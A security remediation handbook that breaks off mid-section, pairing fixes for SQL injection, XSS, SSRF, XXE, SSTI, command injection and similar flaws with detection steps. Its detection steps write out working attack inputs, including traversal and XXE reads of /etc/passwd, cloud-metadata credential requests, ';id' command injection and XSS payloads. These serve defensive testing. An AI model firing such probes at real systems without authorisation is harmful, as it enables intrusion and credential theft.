# Remediation Handbook
## Complete Technical Reference for Security Fixes

**Edition:** v1.0
**Status:** Complete
**Price point:** $19.95

---

> **LEGAL NOTICE**
> This handbook is written for authorized security practitioners, developers, and system administrators fixing vulnerabilities in systems they own or have explicit written permission to modify. Every command, configuration change, and code snippet documented here is a defensive measure. Use only on authorized systems.

---

## How to Use This Handbook

Each section covers one vulnerability class. Structure is identical throughout:

- **What it is** — one-paragraph description
- **Impact** — what an attacker achieves if unmitigated
- **Detection** — how to confirm the vulnerability exists
- **Remediation** — exact commands, code, and configuration values
- **Verification** — how to confirm the fix works
- **Tools** — what you need

No introductions. No filler. Find the vulnerability, go to the section, implement the fix.

---

## TABLE OF CONTENTS

**Web Application**
1. SQL Injection
2. Cross-Site Scripting (XSS)
3. CSRF
4. Authentication Weaknesses
5. JWT Vulnerabilities
6. Insecure Direct Object References (IDOR)
7. Path Traversal
8. Server-Side Request Forgery (SSRF)
9. XML External Entity (XXE)
10. Server-Side Template Injection (SSTI)
11. Command Injection
12. Deserialization Vulnerabilities
13. Open Redirect
14. Business Logic Flaws
15. Race Conditions
16. Second-Order Vulnerabilities
17. Supply Chain Vulnerabilities
18. GraphQL Vulnerabilities
19. WebSocket Vulnerabilities
20. HTTP Request Smuggling

**Authentication & Session**
21. Session Fixation / Hijacking
22. Brute Force
23. Password Reset Flaws
24. OAuth Vulnerabilities
25. API Key Exposure

**Infrastructure & Network**
26. SSL/TLS Misconfigurations
27. HTTP Security Headers
28. Directory Traversal / Exposed Files
29. Exposed Admin Interfaces
30. DNS Security
31. Open Ports and Services
32. Default Credentials
33. Information Disclosure

**Wireless & Physical**
34. Public WiFi / Rogue Access Point
35. RFID Cloning
36. NFC Vulnerabilities
37. Bluetooth Vulnerabilities
38. Physical Access Controls

**Social Engineering**
39. Phishing
40. Vishing
41. Pretexting
42. USB / Drop Attacks

**Advanced**
43. Server Hardening
44. Container Security
45. CI/CD Pipeline Security
46. Logging and Monitoring
47. Incident Response

**Appendices**
- A. Quick Reference Tool Commands
- B. Remediation Checklist
- C. Compliance Mapping

---

# PART ONE — WEB APPLICATION VULNERABILITIES

---

## 1. SQL Injection

### What it is
SQL injection occurs when user-controlled input is concatenated directly into a SQL query. The database interprets the input as SQL syntax rather than data, allowing an attacker to alter query logic, extract data from any table, bypass authentication, or execute OS-level commands via functions like `xp_cmdshell` (MSSQL) or `INTO OUTFILE` (MySQL).

### Impact
Full database read. Table enumeration. Authentication bypass (` ' OR '1'='1`). Data exfiltration. In misconfigured environments: OS command execution, file read/write, privilege escalation to DBA.

### Detection
```bash
# sqlmap automated scan
sqlmap -u "https://target.com/item?id=1" --batch --level=3 --risk=2

# Manual test — append single quote, observe error
curl "https://target.com/item?id=1'"

# Boolean-based blind test
curl "https://target.com/item?id=1 AND 1=1"   # returns normally
curl "https://target.com/item?id=1 AND 1=2"   # should return different result
```

### Remediation

**Python (psycopg2 / SQLAlchemy)**
```python
# WRONG — never do this
query = f"SELECT * FROM users WHERE username = '{username}'"

# CORRECT — parameterized query (psycopg2)
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))

# CORRECT — SQLAlchemy ORM
user = session.query(User).filter(User.username == username).first()

# CORRECT — SQLAlchemy core with text()
from sqlalchemy import text
result = conn.execute(text("SELECT * FROM users WHERE username = :name"), {"name": username})
```

**Node.js (pg / mysql2)**
```javascript
// WRONG
db.query(`SELECT * FROM users WHERE id = ${req.params.id}`)

// CORRECT — pg (PostgreSQL)
const result = await pool.query('SELECT * FROM users WHERE id = $1', [req.params.id])

// CORRECT — mysql2
const [rows] = await conn.execute('SELECT * FROM users WHERE id = ?', [req.params.id])
```

**PHP (PDO)**
```php
// WRONG
$result = mysqli_query($conn, "SELECT * FROM users WHERE id = " . $_GET['id']);

// CORRECT — PDO prepared statement
$stmt = $pdo->prepare('SELECT * FROM users WHERE id = :id');
$stmt->execute([':id' => $_GET['id']]);
$result = $stmt->fetchAll();
```

**Java (JDBC)**
```java
// WRONG
String query = "SELECT * FROM users WHERE name = '" + name + "'";

// CORRECT — PreparedStatement
PreparedStatement stmt = conn.prepareStatement("SELECT * FROM users WHERE name = ?");
stmt.setString(1, name);
ResultSet rs = stmt.executeQuery();
```

**Additional controls:**
- Use least-privilege DB accounts — the app user should not have DROP, CREATE, or FILE privileges
- Enable WAF rules for SQLi patterns (ModSecurity CRS ruleset)
- For MSSQL: disable `xp_cmdshell` — `EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;`

### Verification
```bash
# sqlmap should return "all tested parameters do not appear to be injectable"
sqlmap -u "https://target.com/item?id=1" --batch

# Manual: single quote in all parameters should return generic error, not SQL error
curl "https://target.com/item?id=1'"
# Expected: generic 400/500, no SQL syntax in response body
```

### Tools
sqlmap, Burp Suite Scanner, OWASP ZAP, manual testing

---

## 2. Cross-Site Scripting (XSS)

### What it is
XSS injects client-side JavaScript into pages viewed by other users. **Stored XSS** persists in the database and executes for every visitor. **Reflected XSS** requires the victim to visit a crafted URL. **DOM XSS** manipulates the DOM client-side without hitting the server. All three can be used for session hijacking, credential theft, keylogging, or browser-based exploitation.

### Impact
Session cookie theft (`document.cookie` exfiltration). Account takeover. Keylogging. Phishing overlays. BeEF browser hooking. Stored XSS can affect every user of the application.

### Detection
```bash
# Automated — OWASP ZAP
zap-baseline.py -t https://target.com -r zap_report.html

# Manual — test every input field for reflection
# Payload: <script>alert(1)</script>
# Also test: "><img src=x onerror=alert(1)>
# Also test for DOM XSS: #"><img src=x onerror=alert(1)>
```

### Remediation

**Output encoding — the primary fix**

Every piece of user-supplied data must be encoded for the context it is inserted into.

```python
# Python — Jinja2 (auto-escaping, enable it)
from jinja2 import Environment
env = Environment(autoescape=True)  # escapes HTML by default

# Python — manual encoding when needed
import html
safe_output = html.escape(user_input)

# Node.js — DOMPurify for HTML sanitization
const DOMPurify = require('dompurify');
const clean = DOMPurify.sanitize(dirtyHTML);

# Node.js — he library for HTML encoding
const he = require('he');
const encoded = he.encode(userInput);
```

**Content Security Policy (CSP) — defense in depth**

Add to every HTTP response. This is your last line of defense when output encoding fails.

```
# Nginx — add to server block
add_header Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none';" always;

# Apache — .htaccess or VirtualHost
Header always set Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none';"

# Node.js — helmet middleware
const helmet = require('helmet');
app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'"],
    objectSrc: ["'none'"],
    baseUri: ["'self'"]
  }
}));
```

**HttpOnly cookies** — prevents JavaScript from reading session cookies even if XSS fires
```
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

**DOM XSS — avoid dangerous sinks**
```javascript
// DANGEROUS — do not use with user input
element.innerHTML = userInput
document.write(userInput)
eval(userInput)
location.href = userInput  // open redirect + DOM XSS

// SAFE alternatives
element.textContent = userInput   // renders as text, not HTML
element.setAttribute('data-x', userInput)  // safe attribute assignment
```

### Verification
```bash
# Test that script tags are encoded in output
curl "https://target.com/search?q=<script>alert(1)</script>" | grep -i "script"
# Expected: &lt;script&gt;alert(1)&lt;/script&gt; — encoded, not executed

# Verify CSP header presence
curl -I https://target.com | grep -i content-security-policy
```

### Tools
OWASP ZAP, Burp Suite, DOMPurify, helmet (Node.js), CSP Evaluator (Google)

---

## 3. CSRF (Cross-Site Request Forgery)

### What it is
CSRF tricks an authenticated user's browser into submitting a forged request to the application. Because the browser automatically sends cookies with every request, the application cannot distinguish a legitimate request from a forged one — unless a CSRF token is present.

### Impact
Unauthorized state-changing actions on behalf of authenticated users: password change, email change, fund transfer, account deletion, settings modification.

### Detection
```bash
# Check if state-changing requests include a CSRF token
# In Burp Suite: intercept a POST request — look for csrftoken / _token / X-CSRF-Token parameter
# Remove or alter it — if request succeeds, CSRF is present

# Check SameSite cookie attribute
curl -I https://target.com/login | grep -i set-cookie
# Vulnerable: Set-Cookie: session=abc; (no SameSite)
```

### Remediation

**Synchronizer Token Pattern (server-side)**

```python
# Flask — Flask-WTF handles this automatically
from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)
# In templates: {{ form.hidden_tag() }} or {{ csrf_token() }}

# Django — built-in, enabled by default
# Middleware: django.middleware.csrf.CsrfViewMiddleware
# Template: {% csrf_token %}
# AJAX: include X-CSRFToken header from cookie value

# Node.js — csurf middleware (deprecated but still widely used)
# Modern alternative: use Double Submit Cookie pattern with crypto.randomBytes
const csrf_token = crypto.randomBytes(32).toString('hex');
res.cookie('csrf', csrf_token, { httpOnly: false, secure: true, sameSite: 'Strict' });
// Client sends it back in X-CSRF-Token header; server compares
```

**SameSite Cookie Attribute — simplest modern defense**
```python
# Flask
resp.set_cookie('session', session_id, samesite='Strict', secure=True, httponly=True)

# Django settings.py
SESSION_COOKIE_SAMESITE = 'Strict'
SESSION_COOKIE_SECURE = True
SESSION_COOKIE_HTTPONLY = True

# Node.js / express-session
app.use(session({
  secret: process.env.SESSION_SECRET,
  cookie: { sameSite: 'strict', secure: true, httpOnly: true }
}));
```

**Note:** `SameSite=Strict` alone is sufficient for most applications. Use `Lax` if cross-site GET navigation with cookies is required. Always combine with CSRF tokens for defense in depth.

**Custom request headers for AJAX** — browsers enforce the same-origin policy on custom headers
```javascript
// Client adds header to all AJAX requests
fetch('/api/transfer', {
  method: 'POST',
  headers: { 'X-Requested-With': 'XMLHttpRequest' },
  body: JSON.stringify(payload)
});
// Server validates: if (!req.headers['x-requested-with']) return 403;
```

### Verification
```bash
# Forge a cross-origin POST without the token — should receive 403
curl -X POST https://target.com/change-email \
  -d "email=attacker@evil.com" \
  -H "Cookie: session=valid_session_cookie"
# Expected: 403 Forbidden or redirect, not successful action
```

### Tools
Burp Suite (CSRF PoC generator), manual testing

---

## 4. Authentication Weaknesses

### What it is
Weak password storage, insecure session management, missing MFA, or predictable credentials that allow attackers to gain account access through credential stuffing, brute force, or direct login.

### Impact
Full account takeover. Privilege escalation if admin accounts are compromised. Mass compromise through credential stuffing on reused passwords.

### Detection
```bash
# Check password hash format in a data breach or database dump
# MD5: $1$ prefix (32 hex chars) — weak
# SHA-1: 40 hex chars — weak
# bcrypt: $2b$ prefix — acceptable
# Argon2: $argon2id$ prefix — strong

# Test password policy — try "password" / "123456" / "company2024"
# Check if account enumeration is possible via login response differences
```

### Remediation

**Password hashing — use bcrypt or argon2**

```python
# Python — bcrypt
import bcrypt
# Hash on registration
hashed = bcrypt.hashpw(password.encode('utf-8'), bcrypt.gensalt(rounds=12))
# Verify on login
if bcrypt.checkpw(password.encode('utf-8'), stored_hash):
    ...

# Python — argon2-cffi (preferred for new systems)
from argon2 import PasswordHasher
ph = PasswordHasher(time_cost=2, memory_cost=65536, parallelism=2)
hash = ph.hash(password)
try:
    ph.verify(hash, password)  # raises exception on failure
except:
    ...

# Node.js — bcrypt
const bcrypt = require('bcrypt');
const hash = await bcrypt.hash(password, 12);
const valid = await bcrypt.compare(password, hash);

# PHP
$hash = password_hash($password, PASSWORD_ARGON2ID, ['memory_cost' => 65536, 'time_cost' => 2, 'threads' => 2]);
$valid = password_verify($password, $hash);

# Java — Spring Security
BCryptPasswordEncoder encoder = new BCryptPasswordEncoder(12);
String hash = encoder.encode(rawPassword);
boolean valid = encoder.matches(rawPassword, hash);
```

**Never store**: plaintext, MD5, SHA-1, SHA-256 alone (unsalted), custom encryption.

**Session management**
```python
# Session ID must be regenerated after login (prevents session fixation)
# Flask
from flask import session
session.clear()  # clear old data
# Flask-Login handles this automatically if you use login_user()

# Django — regenerate session on login
from django.contrib.auth import login
login(request, user)  # Django rotates session key automatically

# Node.js — express-session
req.session.regenerate((err) => {
  req.session.userId = user.id;
  res.redirect('/dashboard');
});
```

**Enforce MFA** — use TOTP (Time-based One-Time Password)
```python
# Python — pyotp
import pyotp
secret = pyotp.random_base32()  # store per user, encrypted at rest
totp = pyotp.TOTP(secret)
totp.verify(user_submitted_code)  # True/False
```

### Verification
```bash
# Confirm bcrypt is in use — check stored hash format
# $2b$12$... — bcrypt with cost factor 12 ✓

# Timing attack check — login with valid user vs invalid user
# Response times should be identical (constant-time comparison)
time curl -X POST https://target.com/login -d "user=validuser&pass=wrong"
time curl -X POST https://target.com/login -d "user=nonexistent&pass=wrong"
```

### Tools
hydra, hashcat (for testing existing hashes), OWASP ASVS v4 checklist

---

## 5. JWT Vulnerabilities

### What it is
JSON Web Tokens are commonly used for stateless authentication. Vulnerabilities include: algorithm confusion attacks (`alg: none`, RS256 to HS256 downgrade), weak signing secrets, missing expiry validation, and storing sensitive data in the unencrypted payload.

### Impact
Token forgery. Authentication bypass. Privilege escalation by modifying payload claims. Persistent access even after logout.

### Detection
```bash
# Decode any JWT (base64url decode the three parts)
echo "eyJhbGciOiJIUzI1NiJ9" | base64 -d
# Check header for alg: none or RS256/HS256 confusion potential

# Test alg: none attack — create token with alg:none and remove signature
# If accepted, critical vulnerability

# Test weak secret
hashcat -a 0 -m 16500 <JWT_TOKEN> /usr/share/wordlists/rockyou.txt
```

### Remediation

```python
# Python — PyJWT secure configuration
import jwt
from datetime import datetime, timedelta

SECRET_KEY = os.environ['JWT_SECRET']  # min 32 random bytes, never hardcoded

# Generate token
payload = {
    'sub': user_id,
    'exp': datetime.utcnow() + timedelta(hours=1),
    'iat': datetime.utcnow(),
    'jti': str(uuid.uuid4())  # unique token ID for revocation
}
token = jwt.encode(payload, SECRET_KEY, algorithm='HS256')

# Verify token — explicitly specify algorithm
try:
    decoded = jwt.decode(token, SECRET_KEY, algorithms=['HS256'])  # never ['HS256', 'none']
except jwt.ExpiredSignatureError:
    return 401
except jwt.InvalidTokenError:
    return 401

# RS256 for public/private key signing (preferred for distributed systems)
with open('private.pem', 'rb') as f:
    private_key = f.read()
with open('public.pem', 'rb') as f:
    public_key = f.read()

token = jwt.encode(payload, private_key, algorithm='RS256')
decoded = jwt.decode(token, public_key, algorithms=['RS256'])
# NEVER decode RS256 tokens with HS256 using the public key as secret
```

```javascript
// Node.js — jsonwebtoken secure configuration
const jwt = require('jsonwebtoken');

// Sign
const token = jwt.sign({ userId: user.id }, process.env.JWT_SECRET, {
  algorithm: 'HS256',
  expiresIn: '1h',
  jwtid: require('crypto').randomUUID()
});

// Verify — explicitly list allowed algorithms
const decoded = jwt.verify(token, process.env.JWT_SECRET, {
  algorithms: ['HS256']  // never omit this
});
```

**Key rotation:**
```bash
# Generate a strong HS256 secret
openssl rand -hex 32

# For RS256 key pair
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem
```

**Token revocation** — maintain a Redis blocklist for logout / forced invalidation
```python
import redis
r = redis.Redis()

def revoke_token(jti, exp):
    ttl = exp - int(time.time())
    r.setex(f"revoked:{jti}", ttl, "1")

def is_revoked(jti):
    return r.exists(f"revoked:{jti}")
```

### Verification
```bash
# Attempt alg:none — should return 401
# Craft: {"alg":"none","typ":"JWT"}.{"sub":"admin"}.
python3 -c "import base64; print(base64.urlsafe_b64encode(b'{\"alg\":\"none\",\"typ\":\"JWT\"}').decode())"
# Submit with empty signature — should be rejected

# Confirm expiry is enforced
# Use an expired token — should return 401
```

### Tools
jwt_tool (`python3 jwt_tool.py <token> -T`), hashcat, jwt.io decoder

---

## 6. Insecure Direct Object References (IDOR)

### What it is
IDOR occurs when an application exposes a direct reference to an internal object (database record ID, filename, account number) and fails to verify the requesting user has permission to access that specific object.

### Impact
Horizontal privilege escalation: access any user's data by iterating IDs. Account takeover. Mass data exfiltration without authentication bypass.

### Detection
```bash
# Burp Suite: intercept requests, change numeric ID values
# GET /api/orders/1234 → change to /api/orders/1235 → observe if another user's order is returned

# Automated — Autorize Burp plugin (tests every request with low-privilege token)
# ffuf for parameter fuzzing
ffuf -u "https://target.com/api/user/FUZZ" -w ids.txt -H "Authorization: Bearer <token>"
```

### Remediation

**Server-side authorization check on every object access:**

```python
# Python / Flask — always check ownership
@app.route('/api/orders/<int:order_id>')
@login_required
def get_order(order_id):
    order = Order.query.get_or_404(order_id)
    if order.user_id != current_user.id:  # ALWAYS check this
        abort(403)
    return jsonify(order.to_dict())

# Django — use queryset scoping
def get_order(request, order_id):
    order = get_object_or_404(Order, id=order_id, user=request.user)
    # The user= filter ensures the user can only access their own orders
    return JsonResponse(order.to_dict())
```

```javascript
// Node.js / Express
app.get('/api/orders/:id', authenticate, async (req, res) => {
  const order = await Order.findOne({
    where: { id: req.params.id, userId: req.user.id }  // scope to current user
  });
  if (!order) return res.status(404).json({ error: 'Not found' });
  res.json(order);
});
```

**Use indirect references** — UUIDs instead of sequential integers make guessing harder (not a substitute for authorization checks)
```python
import uuid
# On object creation
record.public_id = str(uuid.uuid4())
# Use public_id in API routes, never the numeric primary key
```

**Role-based access control (RBAC):**
```python
def require_permission(permission):
    def decorator(f):
        @wraps(f)
        def wrapper(*args, **kwargs):
            if not current_user.has_permission(permission):
                abort(403)
            return f(*args, **kwargs)
        return wrapper
    return decorator

@app.route('/admin/users/<int:user_id>')
@require_permission('admin:read_users')
def admin_get_user(user_id):
    ...
```

### Verification
```bash
# Create two test accounts. Log in as Account A. Access Account B's resource by ID.
# Expected: 403 or 404 — not the resource
curl https://target.com/api/orders/B_ORDER_ID \
  -H "Authorization: Bearer A_TOKEN"
# Must return 403, not B's order data
```

### Tools
Burp Suite + Autorize plugin, manual testing, OWASP ZAP

---

## 7. Path Traversal

### What it is
Path traversal (directory traversal) allows an attacker to read files outside the intended directory by injecting `../` sequences into file path parameters. Can also be used for write operations if the vulnerable parameter controls file destinations.

### Impact
Read arbitrary files: `/etc/passwd`, application source code, configuration files containing credentials, SSH private keys, environment files.

### Detection
```bash
# Test file parameters
curl "https://target.com/download?file=../../../etc/passwd"
curl "https://target.com/download?file=..%2F..%2F..%2Fetc%2Fpasswd"
curl "https://target.com/download?file=....//....//etc/passwd"  # double encoding

# Automated
dotdotpwn -m http -h target.com -u "https://target.com/download?file=TRAVERSAL"
```

### Remediation

**Canonicalize and validate paths:**
```python
import os

UPLOAD_DIR = '/var/www/app/files'

def safe_file_path(filename):
    # Remove any path components
    filename = os.path.basename(filename)
    # Build full path
    full_path = os.path.realpath(os.path.join(UPLOAD_DIR, filename))
    # Verify the resolved path is still within the allowed directory
    if not full_path.startswith(os.path.realpath(UPLOAD_DIR) + os.sep):
        raise ValueError("Path traversal detected")
    return full_path
```

```java
// Java
Path basePath = Paths.get("/var/www/app/files").toRealPath();
Path targetPath = basePath.resolve(userInput).normalize();
if (!targetPath.startsWith(basePath)) {
    throw new SecurityException("Path traversal detected");
}
```

```javascript
// Node.js
const path = require('path');
const BASE_DIR = '/var/www/app/files';

function safePath(userInput) {
    const resolved = path.resolve(BASE_DIR, userInput);
    if (!resolved.startsWith(path.resolve(BASE_DIR) + path.sep)) {
        throw new Error('Path traversal detected');
    }
    return resolved;
}
```

**Use allowlists for file access:**
```python
ALLOWED_FILES = {'report.pdf', 'manual.pdf', 'terms.pdf'}

def get_file(filename):
    if filename not in ALLOWED_FILES:
        abort(403)
    return send_file(os.path.join(STATIC_DIR, filename))
```

**Infrastructure-level containment:**
```bash
# Nginx — restrict document root, deny dot files
location / {
    root /var/www/app/public;
    location ~ /\. { deny all; }
}

# chroot / containers — run app process with restricted filesystem access
# Docker: mount only required directories read-only
```

### Verification
```bash
# All traversal sequences should return 400 or 403
curl "https://target.com/download?file=../../../etc/passwd"
# Expected: 400/403, no file contents in response

# Encoded variants should also fail
curl "https://target.com/download?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd"
```

### Tools
dotdotpwn, Burp Suite Intruder, manual testing

---

## 8. Server-Side Request Forgery (SSRF)

### What it is
SSRF causes the server to make HTTP requests to destinations controlled by the attacker. The server's requests originate from inside the network, bypassing firewall rules that block external access to internal services. In cloud environments, the metadata service (`169.254.169.254`) is a critical SSRF target.

### Impact
Access to internal services (Redis, Elasticsearch, internal APIs). Cloud credential theft via metadata service (`http://169.254.169.254/latest/meta-data/iam/security-credentials/`). Port scanning of internal networks. Potential RCE through internal service exploitation.

### Detection
```bash
# Use Burp Collaborator or interactsh to detect out-of-band SSRF
# interactsh setup
interactsh-client -v

# Test URL parameters that fetch remote content
curl "https://target.com/fetch?url=http://YOUR.INTERACTSH.URL"

# Test cloud metadata endpoint
curl "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/"

# Common SSRF-prone parameters: url, uri, path, src, href, redirect, next, callback, img
```

### Remediation

**Allowlist approach (most secure):**
```python
import ipaddress
import socket
from urllib.parse import urlparse
import requests

ALLOWED_SCHEMES = {'https', 'http'}
ALLOWED_HOSTS = {'api.example.com', 'cdn.example.com'}

def safe_fetch(url):
    parsed = urlparse(url)

    # Check scheme
    if parsed.scheme not in ALLOWED_SCHEMES:
        raise ValueError("Scheme not allowed")

    # Check host against allowlist
    if parsed.hostname not in ALLOWED_HOSTS:
        raise ValueError("Host not in allowlist")

    # Resolve and check for private IPs (DNS rebinding mitigation)
    try:
        ip = socket.gethostbyname(parsed.hostname)
        addr = ipaddress.ip_address(ip)
        if addr.is_private or addr.is_loopback or addr.is_link_local:
            raise ValueError("Private/internal IP not allowed")
    except socket.gaierror:
        raise ValueError("DNS resolution failed")

    return requests.get(url, timeout=5, allow_redirects=False)
```

**Block private IP ranges at network level:**
```bash
# iptables — block app server from reaching internal ranges
iptables -A OUTPUT -m owner --uid-owner www-data -d 169.254.169.254 -j DROP
iptables -A OUTPUT -m owner --uid-owner www-data -d 10.0.0.0/8 -j DROP
iptables -A OUTPUT -m owner --uid-owner www-data -d 172.16.0.0/12 -j DROP
iptables -A OUTPUT -m owner --uid-owner www-data -d 192.168.0.0/16 -j DROP
```

**AWS — disable IMDSv1, enforce IMDSv2 (requires header token):**
```bash
aws ec2 modify-instance-metadata-options \
  --instance-id i-XXXXXXXX \
  --http-tokens required \
  --http-endpoint enabled
```

### Verification
```bash
# Internal IP should be blocked
curl "https://target.com/fetch?url=http://127.0.0.1"
# Expected: 400/403, no response from localhost

# Metadata endpoint should be blocked
curl "https://target.com/fetch?url=http://169.254.169.254/"
# Expected: 400/403, no AWS metadata

# DNS resolution to private IP should be blocked
# Point your-test-domain.com to 192.168.1.1, then:
curl "https://target.com/fetch?url=http://your-test-domain.com"
```

### Tools
interactsh, Burp Collaborator, SSRFmap, manual testing

---

## 9. XML External Entity (XXE)

### What it is
XXE is triggered when an XML parser processes externally defined entity references (DOCTYPE declarations). The external entity causes the parser to fetch arbitrary URIs — local files, internal HTTP endpoints, or SMB paths — and include their contents in the parsed document.

### Impact
Local file read (`/etc/passwd`, app config files, SSH keys). SSRF via external entity URIs. Denial of service via billion laughs / recursive entity expansion.

### Detection
```bash
# Test XML input fields with external entity payload
# Submit to any endpoint that accepts XML:
cat > xxe_test.xml << 'EOF'
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
EOF
curl -X POST https://target.com/api/upload \
  -H "Content-Type: application/xml" \
  -d @xxe_test.xml
```

### Remediation

**Disable external entities in every XML parser:**

```python
# Python — defusedxml library (recommended drop-in replacement)
import defusedxml.ElementTree as ET
tree = ET.parse(xml_file)  # safe by default, blocks XXE

# Python — lxml with explicit security settings
from lxml import etree
parser = etree.XMLParser(
    resolve_entities=False,
    no_network=True,
    dtd_validation=False,
    load_dtd=False
)
tree = etree.parse(xml_file, parser)
```

```java
// Java — DocumentBuilderFactory
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
DocumentBuilder db = dbf.newDocumentBuilder();
```

```php
// PHP — disable entity loading
// libxml_disable_entity_loader(true);  // Required for PHP < 8.0 (deprecated in 8.0, removed in 8.2)
// PHP 8.0+: external entity loading is disabled by default

// Safe flag on load — LIBXML_NONET disables network access during XML parsing
// WARNING: Do NOT use LIBXML_NOENT — it ENABLES entity substitution, defeating XXE protection
$dom = new DOMDocument();
$dom->loadXML($xml, LIBXML_NONET);
```

```csharp
// C# / .NET
XmlReaderSettings settings = new XmlReaderSettings();
settings.DtdProcessing = DtdProcessing.Prohibit;  // disable DTD entirely
settings.XmlResolver = null;  // disable external resource resolution
XmlReader reader = XmlReader.Create(stream, settings);
```

**Alternative: switch to JSON.** If XML is not required, migrate the endpoint to JSON — JSON parsers have no equivalent XXE risk.

### Verification
```bash
# Submit XXE payload — /etc/passwd should NOT appear in response
curl -X POST https://target.com/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'
# Expected: XML parsing error or empty entity, not file contents
```

### Tools
Burp Suite, manual testing, defusedxml (Python)

---

## 10. Server-Side Template Injection (SSTI)

### What it is
SSTI occurs when user input is embedded directly into a server-side template that is then rendered. Template engines (Jinja2, Twig, Freemarker, Velocity, Smarty) execute embedded expressions. Attacker-controlled expressions can read server-side variables, execute Python/Java code, and achieve RCE.

### Impact
Remote code execution. Server file read. Environment variable / secret exfiltration. Full server compromise.

### Detection
```bash
# Inject mathematical expression — if it evaluates, SSTI is present
# Submit: {{7*7}} — if output contains 49, Jinja2/Twig SSTI confirmed
# Submit: ${7*7} — Freemarker/Velocity
# Submit: #{7*7} — Ruby ERB

curl "https://target.com/greet?name={{7*7}}"
# SSTI present if response contains: Hello 49
```

### Remediation

**Never concatenate user input into template strings:**

```python
# WRONG — critical SSTI vulnerability
from jinja2 import Template
template = Template("Hello " + username + "!")  # never do this
result = template.render()

# CORRECT — pass as variable to pre-compiled template
from jinja2 import Environment, select_autoescape
env = Environment(autoescape=select_autoescape(['html', 'xml']))
template = env.from_string("Hello {{ username }}!")
result = template.render(username=username)

# ALSO CORRECT — load templates from files only
env = Environment(loader=FileSystemLoader('templates/'), autoescape=True)
template = env.get_template('greet.html')
result = template.render(username=username)
```

```php
// Twig — escape all output, never pass raw input to string templates
$twig = new \Twig\Environment($loader, ['autoescape' => 'html']);
// Use variables, not string concatenation:
echo $twig->render('greet.html', ['name' => $userInput]);
// NEVER: $twig->createTemplate("Hello $userInput")->render([]);
```

**Sandbox mode (when dynamic templates are required):**
```python
# Jinja2 SandboxedEnvironment — restricts access to attributes and methods
from jinja2.sandbox import SandboxedEnvironment
env = SandboxedEnvironment()
template = env.from_string(user_provided_template)  # sandbox limits damage
result = template.render(safe_variable=value)
# Note: sandbox is not bulletproof — avoid user-controlled templates entirely if possible
```

### Verification
```bash
# Mathematical expression should NOT evaluate
curl "https://target.com/greet?name={{7*7}}"
# Expected: Hello {{7*7}} (literal string) OR Hello  (escaped/stripped)
# Failure: Hello 49 (evaluated — SSTI still present)
```

### Tools
tplmap (`python3 tplmap.py -u "https://target.com/?name=test"`), manual testing, Burp Suite

---

## 11. Command Injection

### What it is
Command injection occurs when user input is passed unsanitized to a shell command. The attacker appends shell metacharacters (`;`, `|`, `&&`, backticks) to break out of the intended command and execute arbitrary OS commands.

### Impact
Remote code execution as the application process user. File read/write. Reverse shell. Lateral movement to other internal services.

### Detection
```bash
# Test parameters that invoke system commands
# Payload: ; id # or | whoami or && sleep 5
curl "https://target.com/ping?host=127.0.0.1;id"
curl "https://target.com/convert?file=test.png|id"

# Time-based blind detection
time curl "https://target.com/ping?host=127.0.0.1%3Bsleep+5"
# If response takes 5s longer, blind command injection confirmed
```

### Remediation

**Use subprocess with shell=False (Python):**
```python
import subprocess
import shlex

# WRONG — shell=True with string concatenation
os.system("ping -c 1 " + user_input)
subprocess.run("ping -c 1 " + user_input, shell=True)

# CORRECT — shell=False with list arguments
def safe_ping(host):
    # Validate host format first
    import re
    if not re.match(r'^[a-zA-Z0-9.\-]+$', host):
        raise ValueError("Invalid hostname")
    result = subprocess.run(
        ['ping', '-c', '1', host],  # list form, no shell
        capture_output=True,
        text=True,
        timeout=5
    )
    return result.stdout

# NEVER use shlex.quote if you can use list form instead
# If you must use shell=True, at minimum:
safe_host = shlex.quote(user_input)
subprocess.run(f"ping -c 1 {safe_host}", shell=True)  # still prefer list form
```

```javascript
// Node.js — use execFile or spawn, not exec
const { execFile, spawn } = require('child_process');

// WRONG
exec(`ping -c 1 ${userInput}`, callback);

// CORRECT — execFile does not invoke shell
execFile('ping', ['-c', '1', userInput], (err, stdout) => {
    // userInput cannot inject shell metacharacters
});
```

```java
// Java — use ProcessBuilder with list, not Runtime.exec with string
// WRONG
Runtime.getRuntime().exec("ping -c 1 " + host);

// CORRECT
ProcessBuilder pb = new ProcessBuilder("ping", "-c", "1", host);
pb.redirectErrorStream(true);
Process p = pb.start();
```

**Input validation — allowlist for command parameters:**
```python
import re

VALID_HOSTNAME = re.compile(r'^[a-zA-Z0-9][a-zA-Z0-9.\-]{0,253}$')

def validate_hostname(host):
    if not VALID_HOSTNAME.match(host):
        raise ValueError("Invalid hostname format")
    return host
```

### Verification
```bash
# Shell metacharacters should not execute
curl "https://target.com/ping?host=127.0.0.1;id"
# Expected: ping results for 127.0.0.1, no id output

# Sleep-based test should not delay
time curl "https://target.com/ping?host=127.0.0.1%3Bsleep+5"
# Expected: response in normal time
```

### Tools
commix (`commix --url="https://target.com/ping?host=INJECT*"`), manual testing

---

## 12. Deserialization Vulnerabilities

### What it is
Insecure deserialization occurs when untrusted data is deserialized into application objects. If the language runtime or a third-party library contains usable "gadget chains" — sequences of methods that execute during deserialization — an attacker can achieve RCE by submitting a crafted serialized object.

### Impact
